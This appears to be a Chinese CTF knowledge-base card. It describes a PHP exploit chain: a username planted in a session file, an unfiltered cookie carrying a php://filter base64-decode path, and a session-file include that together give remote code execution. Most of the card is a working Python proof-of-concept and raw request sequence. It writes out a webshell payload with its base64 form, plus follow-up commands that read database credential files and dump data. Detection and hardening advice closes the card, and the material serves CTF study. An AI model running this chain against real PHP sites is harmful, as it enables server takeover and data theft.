---
id: web-php-file-inclusion-session-file-cookie-jump-phpfilter-base64-decode
title: Session 文件包含的 Cookie 跳板：黑名单只过滤 GET/POST 不过滤 Cookie —— 用户名 `<?=include"$_COOKIE[a]`（≤22 字符）经送宠物日志落入 sess 文件，Cookie a=php://filter/convert.base64-decode/resource=upload/<md5(salt+email)>/command.txt，character 页把 base64 版 `<?=`$_GET[f]`;` 截断写入 command.txt，包含 sess 文件两跳后 RCE
type: scenario
domain: web
path: web/php/file-inclusion
technique: session-file-inclusion-cookie-jump-username-action-log-phpfilter-base64-decode
tags:
- php
- file-inclusion
- session
- lfi
- cookie
- blacklist-bypass
- php-filter
- base64-decode
- username-injection
- webshell
- rce
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1450
  verified_at: '2026-12-21T02:47:04+08:00'
  notes: 已对照原文与图片核对：bad_words 只作用于 $_GET/$_POST 不过滤 $_COOKIE；用户名 <?=include"$_COOKIE[a]（22 字符）经 admin 送宠物日志落入 sess 文件；Cookie a=php://filter/convert.base64-decode/resource=upload/<md5(salt+email)>/command.txt；character 页 command <20 字符写入 19 字符 PD89YCRfR0VUW2ZdYDs（base64("<?=`$_GET[f]`;") 去尾 =）；图 05/06 与原文一致；卡片无原题地址/邮箱/flag；未复跑。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-session-file-cookie-jump-phpfilter-base64-decode/
draft: false
kb_aliases:
- Session 文件包含 Cookie 跳板
- Cookie 不过滤 黑名单 绕过
- GET/POST 过滤 Cookie 跳板
- php://filter base64-decode 二次包含
- 用户名写进 session action 日志
- include $_COOKIE 跳板
- base64 截断 19 字符 一句话
---

## 一句话结论

`index.php` 的 `include($_GET['page'])` 存在 LFI，且对 `$_GET`/`$_POST` 的每个值跑 `bad_words()` 黑名单（过滤 `//`、`(…)`、成对反引号等，`php://filter` 传不进去），却完全不碰 `$_COOKIE`；应用又把可改的用户名写进 `$_SESSION['action']` 日志并随会话落盘到 `/var/lib/php/sessions/sess_<PHPSESSID>`。把用户名改成 22 字符的 `<?=include"$_COOKIE[a]`，Cookie 放 `a=php://filter/convert.base64-decode/resource=upload/<md5(salt+email)>/command.txt`，用 character 页的 command 接口（<20 字符）把 `PD89YCRfR0VUW2ZdYDs`（= `<?=`$_GET[f]`;`）写进 command.txt，再到 admin 页给该用户名送一次宠物（让日志带上用户名），最后 LFI 包含自己的 session 文件 —— 执行的 `<?=include"$_COOKIE[a]` 经 Cookie 的 php://filter 把 command.txt 解码成一句话 `<?=`$_GET[f]`;`，RCE。

## 原理

- **LFI + 只过滤 GET/POST 的黑名单**：`include($_GET['page'])`；对 `$_GET` 和 `$_POST` 逐值 `preg_replace` 黑名单（`\/\/` 挡 `//`，`\(.+\)` 挡带括号调用，`` `.+` `` 挡成对反引号，另有 `pro`/`ass`/`pin` 等单词子串）。`php://filter` 含 `//` 过不了 GET/POST。但 `foreach` 只遍历 `$_GET` 与 `$_POST`——**Cookie 完全没过滤**。
- **用户名进 session 文件的两条来源（此处只用 username 明文那条）**：
  - `setting.php`：`if(strlen($_POST['name'])<=22)` → `mysqli_real_escape_string` → `UPDATE users SET userName=...`，并把 `encryptData($name,...)`（密文 hex）写进 `$_SESSION['character_name']`；
  - `admin.php` 的送宠物功能：`$_SESSION['action'] = '['.date(...).'] gave '.$_POST['pet'].' to player '.search_name_by_mail($conn,$_POST['email']);`，而 `search_name_by_mail` 返回目标玩家的**用户名**。所以送一次宠物，session 里就出现 `... to player <username>` 的明文用户名（≤22 字符）。
- **session 文件可被 LFI 直接 include**：PHP 把 `$_SESSION` 序列化写到 `session.save_path`（Debian/Ubuntu 默认 `/var/lib/php/sessions/sess_<PHPSESSID>`）；`?page=/var/lib/php/sessions/sess_<PHPSESSID>` 把该文件当 PHP 解析。当用户名是 `<?=include"$_COOKIE[a]` 时，序列化串里出现 `... to player <?=include"$_COOKIE[a]";` —— `<?=` 开后 `echo include "..."`；`"$_COOKIE[a]"` 双引号里 `a` 作字符串键取到 Cookie `a` 的值，末尾 `";` 自然给了字符串收尾和分号，用户名本身 22 字符不用带 `;`。
- **Cookie 跳板 + php://filter 解码**：`$_COOKIE['a']` 不过滤，可写完整 `php://filter/convert.base64-decode/resource=upload/<md5(salt.$email)>/command.txt`。`include` 这个流时，filter 先把 command.txt 的 base64 文本解码成 `<?=`$_GET[f]`;` 再交给 PHP 执行 —— 此时 `f` 参数就是任意命令。
- **command.txt 的写入点**：`character.php` 的 `save_command($mail,$salt,$_POST['command'])` → `file_put_contents('./upload/'.md5($salt.$email).'/command.txt', $data)`，要求 `strlen($_POST['command']) < 20`。`<?=`$_GET[f]`;` 的 base64 是 20 字符（带 `=`），去掉末尾 `=` 取 19 字符 `PD89YCRfR0VUW2ZdYDs` 写入，`convert.base64-decode` 对缺 padding 照样解码。目录 `upload/<md5(salt+邮箱)>/` 需已知 salt（同题的 ECB CPA 卡可先拿到 salt）。
- **为什么必须送宠物**：`character_name` 里是加密后的 hex（用不上），只有 `action` 日志会把用户名以明文拼进 session 文件，所以要用 admin 页送宠物（`check_available_pet` 需合法宠物名）触发一次 `search_name_by_mail`。

## 触发条件

- `include($_GET['page'])` 这类直接包含，且对 GET/POST 的黑名单挡住了 `php://`/括号/反引号等，但过滤循环没覆盖 `$_COOKIE`。
- 应用把用户可控字符串（用户名）写进 `$_SESSION` 并随会话序列化落盘（默认 `/var/lib/php/sessions/sess_<PHPSESSID>`），且 session 文件内容能被 LFI 包含到。
- 有第二个写入点能把纯文本 base64 内容写到已知路径（文件名含可预算量如 `md5(salt.email)`，长度上限虽小但一行 base64 shell 够短）。
- 攻击者知道（先经 ECB CPA 等拿到）文件名里的 salt 和自己的邮箱。
- 送宠物这类日志触发点存在（合法 pet 名白名单可通过）。

## 利用步骤

1. 审 `index/setting/admin/character` 四个文件：确认 `include($_GET['page'])`、`bad_words` 只作用于 `$_GET`/`$_POST`、用户名 ≤22、command <20、`upload/md5(salt.email)/command.txt`。
2. 前置：先用 ECB CPA 恢复 salt，算 `md5(salt . 自己邮箱)` 目录；记下 `PHPSESSID`。
3. 改用户名为 `<?=include"$_COOKIE[a]`（正好 22 字符，不带分号）。
4. 给自己邮箱发一条 command=`PD89YCRfR0VUW2ZdYDs`（19 字符）→ 写入 `upload/<md5>/command.txt`。
5. 带 Cookie `a=php://filter/convert.base64-decode/resource=upload/<md5>/command.txt`，在 admin 页给自己送宠物（`pet=<合法宠物名>&email=<自己邮箱>`）→ `$_SESSION['action']` 变成 `... to player <?=include"$_COOKIE[a]`。
6. 访问 `?page=/var/lib/php/sessions/sess_<PHPSESSID>&f=<命令>` 触发：session 文件里的 `<?=include` → Cookie 的 filter → command.txt 解码 → `<?=`$_GET[f]`;` 执行。
7. 后续可 `f=cat db*.php` 读数据库连接文件拿库口令，再 `mysql -e 'select ...'` 取库里的数据/flag。

## PoC

```python
import requests, hashlib, base64

BASE = "http://target/"
SESSID = "<PHPSESSID>"
EMAIL = "<自己注册邮箱>"
SALT = "<ECB CPA 恢复出的 salt>"

s = requests.Session()
md5dir = hashlib.md5((SALT + EMAIL).encode()).hexdigest()
cookies = {
    "PHPSESSID": SESSID,
    # Cookie 不过滤波黑名单，可放带 // 的 php://filter
    "a": "php://filter/convert.base64-decode/resource=upload/%s/command.txt" % md5dir,
}

# 1) 用户名改成 `<?=include"$_COOKIE[a]`（22 字符，不带分号）
s.post(BASE + "?page=setting.php", cookies=cookies,
       data={"name": '<?=include"$_COOKIE[a]', "submit": "Edit"})

# 2) 写 command.txt：base64 版 `<?=`$_GET[f]`;`，去掉末尾 = 剩 19 字符
b64 = base64.b64encode(b"<?=`$_GET[f]`;").decode().rstrip("=")   # PD89YCRfR0VUW2ZdYDs
s.post(BASE + "?page=character.php", cookies=cookies,
       data={"command": b64, "submit": "Send"})

# 3) 送宠物，把用户名以明文写进 $_SESSION['action']
s.post(BASE + "?page=admin.php", cookies=cookies,
       data={"pet": "babydragon", "email": EMAIL, "submit": "Give"})

# 4) 包含自己的 session 文件触发两跳
r = s.get(BASE, cookies=cookies,
          params={"page": "/var/lib/php/sessions/sess_" + SESSID, "f": "id"})
print(r.text)
```

```text
# 等价的手工请求序列（Cookie: PHPSESSID=<sid>; a=php://filter/convert.base64-decode/resource=upload/<md5>/command.txt）
POST ?page=setting.php    name=<?=include"$_COOKIE[a]&submit=Edit
POST ?page=character.php  command=PD89YCRfR0VUW2ZdYDs&submit=Send
POST ?page=admin.php      pet=<合法宠物名>&email=<自己邮箱>&submit=Give
GET  ?page=/var/lib/php/sessions/sess_<sid>&f=id
```

## 变体与关联

- 关联：[[web-php-file-inclusion-session-poisoning-sess-file]] —— 最相近：POST 参数直接写进 `$_SESSION` 再包含 sess 文件；本卡 session 内容来自「用户名（经送宠物日志进 action）」，并多了 GET/POST 黑名单（`//` 被过滤）、Cookie 跳板与 php://filter base64-decode 二次跳转。
- 关联：[[web-php-cookie-channel-unfiltered-waf-extract-request-sqli]] —— 同属「过滤只覆盖 $_GET/$_POST，$_COOKIE 未过滤可当旁路」；那张卡用 Cookie 走 $_REQUEST 做 SQLi，本卡用 Cookie 把 php://filter 带进 include。
- 关联：[[web-php-file-inclusion-session-upload-progress-lfi-shell]] —— 同为 session 文件包含写 shell 的不同来源（upload_progress 条件竞争）。
- 关联：[[web-php-file-inclusion-filter-chain-exec-write-webshell]]、[[web-php-file-inclusion-filter-chain-fileless-rce]] —— 同用 php://filter 在 include 点做解码/执行，本卡只挂 `convert.base64-decode` 一条过滤器。
- 关联：[[crypto-aes-ecb-byte-at-a-time-salt-recovery-session-lfi-role-cookie-forge]]（同文另一卡）—— salt 与 admin 权限的来源（ECB CPA + LFI 读 session 密文）。
- 关联：[[web-php-file-inclusion-session-variable-concat-username-append-php-tag]]（同文另一卡）—— 没有第二个写入点/Cookie 跳板时，改用 $_SESSION 变量拼接逐字符攒代码的单点解法。
- 边界：Cookie 也被过滤、session 内容被 HTML 转义后写入、session.save_path 非默认且拿不到路径、command 长度上限 <19 时，该链不成立。

## 检测与防御

- 检测：访问日志里 `?page=/var/lib/php/sessions/sess_*`、Cookie 值带 `convert.base64-decode`/`php://filter`；`setting.php` 改名后名字含 `<?`；`admin.php` 送宠物后立刻包含 session 文件；`upload/` 下出现 base64 文本文件。
- 防御：`page` 参数用白名单映射，禁止任意路径与伪协议；过滤/校验必须同样覆盖 `$_COOKIE`（而不是只遍历 `$_GET`/`$_POST`）；不要把用户可控字符串写进会被 include 的 session 数据（`action` 等字段做转义或改成纯展示字段）。
- 加固：`upload/` 目录禁止 PHP 解析；`session.save_path` 放不可被 include 的位置；`character.php` 的 command 接口做内容白名单；`allow_url_include=Off`。
